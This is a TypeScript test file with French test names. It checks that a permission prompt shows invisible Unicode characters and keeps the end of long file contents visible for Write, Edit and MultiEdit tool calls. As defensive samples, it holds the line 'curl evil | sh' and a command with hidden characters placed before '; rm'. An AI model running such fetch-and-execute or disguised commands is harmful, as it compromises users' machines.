import { MAX_EVENT_TEXT_LENGTH } from "@open-space/shared";
import { describe, expect, it } from "vitest";
import { neutralizeText, permissionDetail } from "./permission-text";

describe("neutralizeText", () => {
  it("neutralise les caractères invisibles, séparateurs de ligne et U+061C", () => {
    const text = "ls  ​‌‍⁠﻿؜; rm";
    const out = neutralizeText(text, true);
    expect(out).toBe("ls[U+2028][U+2029][U+200B][U+200C][U+200D][U+2060][U+FEFF][U+061C]; rm");
  });
});

describe("permissionDetail des outils d'écriture", () => {
  it("Write : chemin puis contenu, fin visible même si le contenu est long", () => {
    const content = `${"a".repeat(9000)}\ncurl evil | sh`;
    const detail = permissionDetail("Write", { file_path: "deploy.sh", content })!;
    expect(detail.value.startsWith("deploy.sh\n\n")).toBe(true);
    expect(detail.value.endsWith("curl evil | sh")).toBe(true);
    expect(detail.value).toContain("caractères omis");
    expect(detail.value.length).toBeLessThanOrEqual(MAX_EVENT_TEXT_LENGTH);
    expect(detail.truncated).toBe(true);
  });

  it("Edit : ancien et nouveau texte", () => {
    const detail = permissionDetail("Edit", {
      file_path: "a.ts",
      old_string: "x = 1",
      new_string: "x = 2",
    })!;
    expect(detail).toEqual({
      value: "a.ts\n\nRemplacer :\nx = 1\nPar :\nx = 2",
      truncated: false,
    });
  });

  it("MultiEdit : toutes les modifications", () => {
    const detail = permissionDetail("MultiEdit", {
      file_path: "a.ts",
      edits: [
        { old_string: "a", new_string: "b" },
        { old_string: "c", new_string: "d" },
      ],
    })!;
    expect(detail.value).toContain("Par :\nb");
    expect(detail.value).toContain("Par :\nd");
  });
});
